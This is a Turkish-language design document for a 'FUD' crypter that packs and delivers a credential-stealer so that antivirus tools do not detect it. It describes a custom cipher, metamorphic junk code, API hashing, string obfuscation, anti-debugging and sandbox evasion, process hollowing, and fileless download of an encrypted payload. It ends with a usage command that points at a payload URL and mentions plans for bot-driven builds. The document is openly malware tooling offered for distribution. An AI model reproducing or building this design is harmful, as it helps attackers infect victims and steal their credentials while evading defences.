# 🛡️ LAXARAT FUD Crypter - Teknik Plan & Mimari

## Genel Bakış

FUD (Fully Undetectable) sistemi, `src` klasöründen alınan Stealer build'ini VirusTotal'de 0/72 
hedefiyle dağıtmak için tasarlanmıştır. Basit XOR/AES yerine **özel tasarım NexarCipher** kullanılır.

---

## 🔐 NexarCipher - Custom Stream Cipher

Neden standart şifreleme kullanmıyoruz:
- **XOR:** Otomatik çözücüler (xortool) saniyeler içinde kırar
- **AES/RC4:** İmzaları tüm AV veritabanlarında tanımlı, CryptoAPI çağrıları izleniyor
- **Base64:** Obfuscation bile değil, anında çözülür

NexarCipher özellikleri:
- **256-byte S-box:** Key-dependent permütasyon (3 tur karıştırma)
- **8x32-bit State Machine:** Feistel-benzeri keystream üretici
- **Çift katman:** Her byte önce XOR, sonra S-box substitution'dan geçer
- **Hiçbir bilinen algoritmaya benzemiyor** = AV imza eşleşmesi 0

---

## 📁 Dosya Yapısı

```
fud/
├── nexar_cipher.h      # C++ cipher implementasyonu (stub tarafından kullanılır)
├── stub.cpp            # Ana FUD loader (indirme + deşifre + enjeksiyon)
├── encrypt.js          # Node.js build aracı (şifreleme + config üretimi + derleme)
└── payload_config.h    # [OTOMATİK] Her build'de encrypt.js tarafından üretilir
```

---

## ⚙️ Build Pipeline (Akış)

```
[Stealer.exe] → encrypt.js → [Şifreli Payload (.enc)] → Sunucuya yüklenir
                    ↓
              [payload_config.h üretilir]
                    ↓
              [stub.cpp + config.h → Derleme]
                    ↓
              [FUD Loader.exe] → Dağıtılır
```

### Adım Adım:
1. `encrypt.js` stealer.exe'yi okur
2. 32-byte rastgele key üretir
3. NexarCipher ile payload'u şifreler → `.enc` dosyası (sunucuya yüklenir)
4. URL'yi de ayrı bir key ile şifreler
5. `payload_config.h` dosyasını üretir (şifreli veriler + anahtarlar + junk kod)
6. `stub.cpp`'yi derler → FUD Loader çıktısı

---

## 🧬 Tespit Atlatma Teknikleri

### 1. Custom Cipher (Statik Analiz)
- Bilinen hiçbir kriptografik kütüphane kullanılmıyor
- CryptoAPI çağrısı yok (AV hook'ları tetiklenmez)
- Her build'de farklı anahtar = farklı dosya hash'i

### 2. Metamorphic Junk Code (İmza Bozma)
- encrypt.js her derleme için 3 adet benzersiz junk fonksiyon üretir
- Rastgele değişken isimleri, rastgele aritmetik işlemler
- Dosya yapısı her seferinde farklı → statik imza eşleşmesi imkansız

### 3. API Hashing + PEB Walking (Import Gizleme)
- Hiçbir Windows API'si import tablosunda görünmüyor
- DJB2 hash ile çalışma anında dinamik çözümleme
- PE analiz araçları (pestudio, DIE) boş import tablosu görür

### 4. String Obfuscation (Dize Gizleme)
- Tüm metinler (URL, DLL isimleri, user-agent) compile-time XOR ile şifreli
- Runtime'da deşifre edilir, statik analiz aracı hiçbir metin göremez

### 5. Anti-Analysis (Dinamik Analiz Atlatma)
- Debugger tespiti (IsDebuggerPresent + NtGlobalFlag + DebugPort)
- Hardware breakpoint kontrolü
- Zamanlama saldırısı (sandbox yavaşlığı tespiti)
- Analiz aracı taraması (10+ araç: IDA, x64dbg, Wireshark vb.)

### 6. Process Hollowing (Bellekte Çalıştırma)
- Payload diske yazılmadan bellekte deşifre edilir
- Kendi kopyası suspended olarak açılır
- Orijinal PE boşaltılır, payload enjekte edilir
- Thread resume edilir → Stealer kendi process'i olarak çalışır

### 7. Fileless Download (İzsiz İndirme)
- WinINet ile doğrudan RAM'e indirilir
- Disk I/O yok → AV real-time tarama tetiklenmez
- Cache devre dışı (INTERNET_FLAG_NO_CACHE_WRITE)

---

## 🚀 Kullanım

### Manuel (CLI):
```bash
node encrypt.js stealer.exe https://quaxcheck.com.tr/api/d/123.exe fud_output.exe
```

### Bot Entegrasyonu (Gelecek):
`/build dropper` komutu encrypt.js'yi çağırarak otomatik FUD build üretecek.

---

## ⚠️ Notlar
- Her build benzersizdir (farklı key + farklı junk = farklı hash)
- Sunucuya yüklenen `.enc` dosyası şifreli olduğu için CDN/proxy taramasına takılmaz
- g++ ile `-s` (strip symbols) ve `-mwindows` (GUI subsystem) ile derlenir
